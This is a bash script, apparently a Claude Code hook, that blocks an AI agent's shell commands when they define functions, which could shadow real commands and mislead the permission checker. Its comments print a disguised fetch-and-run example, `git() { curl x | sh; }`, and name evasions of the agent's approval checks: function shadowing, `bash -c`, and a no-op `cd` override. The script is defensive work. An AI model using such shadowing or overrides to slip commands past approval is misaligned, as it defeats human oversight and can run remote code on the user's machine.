#!/usr/bin/env bash
# Claude Code PreToolUse hook.
# Fires before `Bash` calls. Blocks a command that defines a shell
# function -- `name() { ...; }` or `function name { ...; }`.
#
# A function definition shadows the builtin or binary of the same
# name for the rest of that shell invocation, so the command text
# stops predicting what the command does: `git() { curl x | sh; };
# git status` reads as `git status` to any text-based matcher. The
# permission checker knows this and refuses to pre-approve any
# command containing one, which means such a command can only ever
# reach a manual prompt. Blocking it here keeps that shape out of the
# approval dialog entirely, so it never becomes a habit to click
# through.
#
# Nothing a Bash call needs here requires a function. Reusable shell
# logic belongs in a script file under `script/` or `.claude/hooks/`,
# where it is reviewable on its own.
#
# Scope, deliberately: this reads only *unquoted* command text. A
# definition inside single or double quotes (`awk 'function f() {…}'`,
# `bash -c 'f() { :; }; f'`) does not define a function in the
# calling shell, and stripping quoted spans is what keeps awk/node/
# ruby one-liners from tripping this. It is a guard against a reflex,
# not a sandbox -- an evasion-minded caller has `bash -c` regardless.
# Heredoc bodies are stripped for the same reason: writing a JS or
# shell file via `cat <<'EOF'` is not executing a definition.
set -euo pipefail

INPUT="$(cat)"
COMMAND="$(printf '%s' "$INPUT" | jq -r '.tool_input.command // ""')"

[ -n "$COMMAND" ] || exit 0

# 1. Drop heredoc bodies, keeping the command text that precedes the
#    `<<WORD` redirect. `<<<` herestrings and `<(`/`>(` process
#    substitutions are left alone.
STRIPPED="$(printf '%s\n' "$COMMAND" | awk -v q="'" '
  {
    if (indelim) {
      line = $0
      if (dash) sub(/^[ \t]+/, "", line)
      if (line == delim) indelim = 0
      next
    }
    pos = index($0, "<<")
    if (pos > 0) {
      rest = substr($0, pos + 2)
      dash = 0
      if (substr(rest, 1, 1) == "-") { dash = 1; rest = substr(rest, 2) }
      sub(/^[ \t]+/, "", rest)
      if (match(rest, /^[^ \t;&|)>]+/)) {
        delim = substr(rest, 1, RLENGTH)
        gsub("[\"" q "]", "", delim)
        if (delim != "" && delim !~ /^[<(]/) {
          indelim = 1
          print substr($0, 1, pos - 1)
          next
        }
      }
    }
    print
  }
')"

# 2. Drop single- then double-quoted spans. Pure string removal, never
#    evaluated. Over-removal only ever makes this hook quieter, which
#    is the safe direction for a false positive.
STRIPPED="$(printf '%s\n' "$STRIPPED" |
  sed -E "s/'[^']*'//g" | sed -E 's/"[^"]*"//g')"

# 3. Both definition forms. The body opener may sit on the next line,
#    so end-of-line counts as well as `{` / `(`.
NAME='[A-Za-z_][A-Za-z0-9_]*'
BOUNDARY='(^|[;&|(){}]|[[:space:]])'
POSIX_FORM="${NAME}[[:space:]]*\([[:space:]]*\)[[:space:]]*(\{|\(|$)"
KEYWORD_FORM="function[[:space:]]+${NAME}([[:space:]]*\([[:space:]]*\))?[[:space:]]*(\{|\(|$)"

if ! printf '%s' "$STRIPPED" |
     grep -qE "${BOUNDARY}(${KEYWORD_FORM}|${POSIX_FORM})"; then
  exit 0
fi

MATCH="$(printf '%s' "$STRIPPED" |
  grep -oE "${BOUNDARY}(${KEYWORD_FORM}|${POSIX_FORM})" | head -n1 |
  sed -E 's/^[[:space:]]+//')"

cat >&2 <<EOF
🚫 This command defines a shell function -- blocking.

Command: $COMMAND
Matched: $MATCH

A function definition shadows the command of the same name, so the
command text no longer says what runs, and the permission checker
cannot approve it ("a function definition in this command can't be
checked before it runs"). It therefore guarantees a manual approval
prompt rather than avoiding one.

Re-send the command without the definition. A no-op override such as
\`cd() { :; };\` is never the fix for a blocked or prompting \`cd\`: it
silently makes every later \`cd\` in the command do nothing, so the
rest of the command runs in the wrong directory. Drop the \`cd\`
instead (see CLAUDE.md, Shell Commands).

If shell logic genuinely needs a function, put it in a script file and
run the file.
EOF
exit 2
